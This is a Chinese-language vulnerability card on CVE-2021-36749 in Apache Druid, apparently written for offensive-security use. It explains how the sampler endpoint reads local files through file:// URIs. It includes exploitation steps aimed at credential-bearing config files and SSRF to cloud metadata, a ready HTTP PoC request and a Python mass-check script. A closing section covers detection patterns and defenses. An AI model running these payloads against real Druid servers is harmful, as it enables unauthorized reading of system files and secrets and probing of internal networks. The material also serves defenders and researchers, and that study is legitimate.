---
id: web-java-component-druid-loaddata-sampler-http-uris-file-read
title: Apache Druid LoadData sampler 的 HTTP inputSource 接受 file:// uris 任意文件读取（CVE-2021-36749）
type: scenario
domain: web
path: web/java/component
technique: druid-loaddata-sampler-http-uris-file-read
aliases:
- CVE-2021-36749
- Druid 任意文件读取
- Druid Load data 文件读取
- /druid/indexer/v1/sampler
- inputSource uris
- file:///etc/passwd
- Druid SSRF
tags:
- druid
- java
- file-read
- ssrf
- cve
- http-input-source
- unauthenticated
- apache
cve:
- CVE-2021-36749
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: Apache Druid < 0.22
verification:
  verified_by: verifier-V718
  verified_at: '2026-11-14T01:50:13+08:00'
  notes: 已对照原文核对：CVE-2021-36749 与显式影响版本 Apache Druid < 0.22 见原文（环境为 vulhub druid 0.20.0，图33/34）；sampler 端点 POST /druid/indexer/v1/sampler?for=connect、inputSource.type=http 的 uris=[file:///etc/passwd]、regex pattern=(.*) columns=[raw] 请求体与图37（Burp 响应 data[].input.raw=root:x:0:0:root:/root:/bin/bash）及图35/39/40 控制台/脚本回显一致；file:// 任意读与 SSRF 变体的原理表述准确，SSRF 在卡中标注为变体（原文仅复现 file://），未升格为结论。dedup 最高外部候选 web-java-deserialization-jndi-druid-kafka-sasl-jaas-jndi 为同一 sampler 入口但 sink 不同（Kafka SASL JNDI），非同一利用链，并列保留成立；kapka oauthbearer 卡同为 sampler 载体但 CVE/机制不同。已修正 Python 检测核心标注为“按原文逻辑精简”（原文对首个 payload 判断后即 break）。未验证点：未本地复跑 PoC；Windows win.ini 分支与 SSRF 未在原文复现。
---

## 一句话结论

Apache Druid 的 Load Data 采样接口 `POST /druid/indexer/v1/sampler?for=connect` 接受客户端提交的 ingestion spec，其中 `ioConfig.inputSource.type=http` 的 `uris` 数组本意是拉取远程 HTTP 数据源，但底层按通用 URL 处理、未限制 scheme：把 `uris` 写成 `file:///etc/passwd`（Windows 为 `file:///C:/Windows/win.ini`），服务端就会把本地文件当作数据源读取并按每行解析，内容随采样结果 `data[].input.raw`/`parsed.raw` 返回；该接口在未启用 Druid 认证时未授权可达，构成任意文件读取（同一参数也可指向内网 HTTP 服务做 SSRF）。

## 原理

- **Load Data 采样接口**：Druid 控制台（unified-console）的 Load data 页面提交 ingestion spec 到 `/druid/indexer/v1/sampler?for=connect` 做采样预览；spec 结构包含 `type: index`、`spec.ioConfig.inputSource`、`inputFormat`、`dataSchema`、`samplerConfig`。`inputSource.type=http` 表示从 HTTP 远程地址读原始数据，`uris` 是地址数组。
- **file:// 为什么能读本地文件**：HTTP InputSource 在拉取 `uris` 时走 JDK 的通用 URL/流处理链路，没有把允许的协议限制为 `http/https`；`file:` 协议由 JDK 内置的 `file` URL handler 处理，直接返回本地文件内容。于是所谓的“HTTP 数据源”变成了任意本地文件读取。
- **为什么内容会回显**：采样流程把读到的字节交给 `inputFormat`（本例 `type=regex, pattern=(.*), columns=[raw]`）逐行解析，再把每条记录的 `input.raw` 与 `parsed.raw` 放入响应 JSON 的 `data` 数组返回；攻击者从响应里直接看到 `/etc/passwd` 各行。
- **认证面**：Druid 默认不强制认证，`/druid/indexer/*` 在暴露的 8888 控制台端口上可达；若部署开启了 basic security，则需要任意可用账号（CVE-2021-36749 的公开描述即“已认证用户可读取本地文件/内网”）。
- **与同端点的其他 sink 的区别**：同一 sampler 接口还接收 `ioConfig.consumerProperties`（Kafka）与 `inputSource.type=kafka` 等配置，可触发 Kafka SASL/JNDI 类漏洞；本卡是 `inputSource.type=http` 的 `uris` 字段直接被当作文件/URL 读取，两者入口相同但 sink 不同。
- **SSRF 变体**：把 `uris` 换成内网地址（如云元数据 `http://169.254.169.254/...`、内网管理端口）即可让 Druid 服务器发起请求，响应中的采样内容可回显部分内网响应；对只返回二进制/非同构内容的端点，可用 `inputFormat` 调整解析方式提高回显成功率。

## 触发条件

- 目标运行 Apache Druid < 0.22（原文标注），且控制台/Overlord 的 `/druid/indexer/v1/sampler` 可从攻击者网络访问（常见 8888 端口，或经反代暴露）。
- Druid 未启用认证，或攻击者持有任意可用账号。
- 目标进程对要读取的文件有读权限（Druid 以部署用户运行，通常可读 `/etc/passwd`、应用配置、密钥文件等）。
- 请求体可被服务端接受为合法 ingestion spec（`samplerConfig` 等字段齐全），且目标能返回采样结果。

## 利用步骤

1. 探测 Druid：访问 `/unified-console.html`、`/status` 或响应头/页面版本确认 Druid 与版本；确认 `/druid/indexer/v1/sampler?for=connect` 可达。
2. 构造最小 ingestion spec：`type=index`，`ioConfig.inputSource.type=http`、`uris=["file:///etc/passwd"]`，`inputFormat.type=regex`、`pattern=(.*)`、`columns=["raw"]`，补 `dataSchema`（timestampSpec 可指向不存在的列）与 `samplerConfig.numRows/timeoutMs`。
3. 以 `Content-Type: application/json` POST 到 `/druid/indexer/v1/sampler?for=connect`；观察响应 `data[].input.raw` 是否出现 `root:x:0:0:...`。
4. Windows 目标把 URI 换成 `file:///C:/Windows/win.ini`，以 `[fonts]` 等段名判断命中；也可读取应用配置（如 `file:///opt/druid/conf/druid/...`）寻找数据库/云凭据。
5. 需要 SSRF 时把 `uris` 换成内网 URL，按目标响应调整 `inputFormat`（regex/json/csv）让内容进入 `parsed` 字段回显。
6. 批量验证时对每个目标只发一次探测请求（如 `/etc/passwd`），避免对生产采样接口造成压力。

## PoC

```http
POST /druid/indexer/v1/sampler?for=connect HTTP/1.1
Host: target:8888
Content-Type: application/json
Content-Length: 423

{"type":"index","spec":{"type":"index","ioConfig":{"type":"index","inputSource":{"type":"http","uris":["file:///etc/passwd"]},"inputFormat":{"type":"regex","pattern":"(.*)","columns":["raw"]}},"dataSchema":{"dataSource":"sample","timestampSpec":{"column":"!!!_no_such_column_!!!","missingValue":"1970-01-01T00:00:00Z"},"dimensionsSpec":{}},"tuningConfig":{"type":"index"}},"samplerConfig":{"numRows":500,"timeoutMs":15000}}
```

响应中 `data[].input.raw` / `parsed.raw` 出现 `root:x:0:0:root:/root:/bin/bash` 即存在漏洞；Windows 目标读 `file:///C:/Windows/win.ini` 看 `[fonts]`。

Python 检测核心（requests 版本，按原文逻辑精简；原文对 uris 列表中首个元素判断后即 break）：

```python
import requests
url = "http://target:8888/druid/indexer/v1/sampler?for=connect"
for uri in ["file:///etc/passwd", "file:///C:/Windows/win.ini"]:
    spec = {"type":"index","spec":{"type":"index","ioConfig":{"type":"index",
        "inputSource":{"type":"http","uris":[uri]},
        "inputFormat":{"type":"regex","pattern":"(.*)","columns":["raw"]}},
        "dataSchema":{"dataSource":"sample",
            "timestampSpec":{"column":"!!!_no_such_column_!!!","missingValue":"1970-01-01T00:00:00Z"},
            "dimensionsSpec":{}},
        "tuningConfig":{"type":"index"}},
        "samplerConfig":{"numRows":500,"timeoutMs":15000}}
    r = requests.post(url, json=spec, timeout=10, verify=False, allow_redirects=False)
    if "root:x" in r.text or "[fonts]" in r.text:
        print("[+] vulnerable:", uri)
        break
```

说明：JSON 请求必须用 `json=spec`（`data=` 会按表单编码导致服务端 400）；原文环境为 Druid 0.20.0，PoC 未在本机复跑。

## 变体与关联

- **同端点其他 sink**：Druid sampler 的 `inputSource.type=kafka` + `consumerProperties` 触发 Kafka SASL JNDI（见 [[web-java-deserialization-jndi-druid-kafka-sasl-jaas-jndi]]）；Kafka OAUTHBEARER 的 `token.endpoint.url=file://` 经 Druid sampler 载体读文件（见 [[web-java-component-kafka-client-oauthbearer-token-endpoint-url-file-read]]）。
- **Druid 其他攻击面**：默认口令进入监控台（见 [[web-java-component-druid-monitor-default-credentials]]）、StatView 未授权 websession JSON（见 [[web-java-component-druid-statview-unauth-websession-json]]）、URI 监控导出业务路由（见 [[web-java-component-druid-uri-monitor-route-discovery-sequential-id-pii-dump]]）。
- **变体**：`uris` 可传多个文件并行读取；`inputFormat` 换成 `json`/`csv` 适配不同文件；同一 spec 也可指向 `http://` 内网地址做 SSRF（含云元数据、内部管理端口）；部分版本/部署把 sampler 限制在内网，可经 SSRF/代理链绕过网络边界。
- **关联**：任意文件读取的通用落地与后利用见 web/generic/file-inclusion 目录；Druid 的 JNDI 链见 [[web-java-deserialization-jndi-druid-datasource-factory-h2-init]]。
- **边界**：Druid >= 0.22 已修复 scheme 限制；开启认证且无可用账号、sampler 端点被网关禁用、Druid 进程对目标文件无读权限、响应不回显采样数据时链断。

## 检测与防御

- **升级**：升级 Apache Druid 到 0.22 及以上（修复 scheme 限制）；同时评估 0.22 后 sampler/Kafka 配置的其他注入面。
- **暴露面**：`/druid/indexer/*` 与 `/druid/*` 不暴露公网，仅内网/管理网访问；控制台前置认证代理；禁止未授权访问 unified-console 与 Overlord API。
- **认证与权限**：启用 Druid basic security（`druid.auth.enabled=true` 并配置 authenticator/authorizer），按角色限制 ingestion/sampler 权限；Druid 进程以低权限用户运行，减少可读敏感文件。
- **检测**：审计 `/druid/indexer/v1/sampler` 请求体中的 `uris` 是否含 `file:`、`jar:`、`netdoc:` 等非 http(s) scheme，或指向内网/元数据地址；监控包含 `inputSource.type=http` 且 `uris` 非常规业务域名的请求；对响应中出现的 `/etc/passwd` 模式做 DLP。
- **响应**：封禁来源、轮换 Druid 进程可读的凭据/密钥、检查同网段其他 Druid 与内网被 SSRF 访问的服务日志。
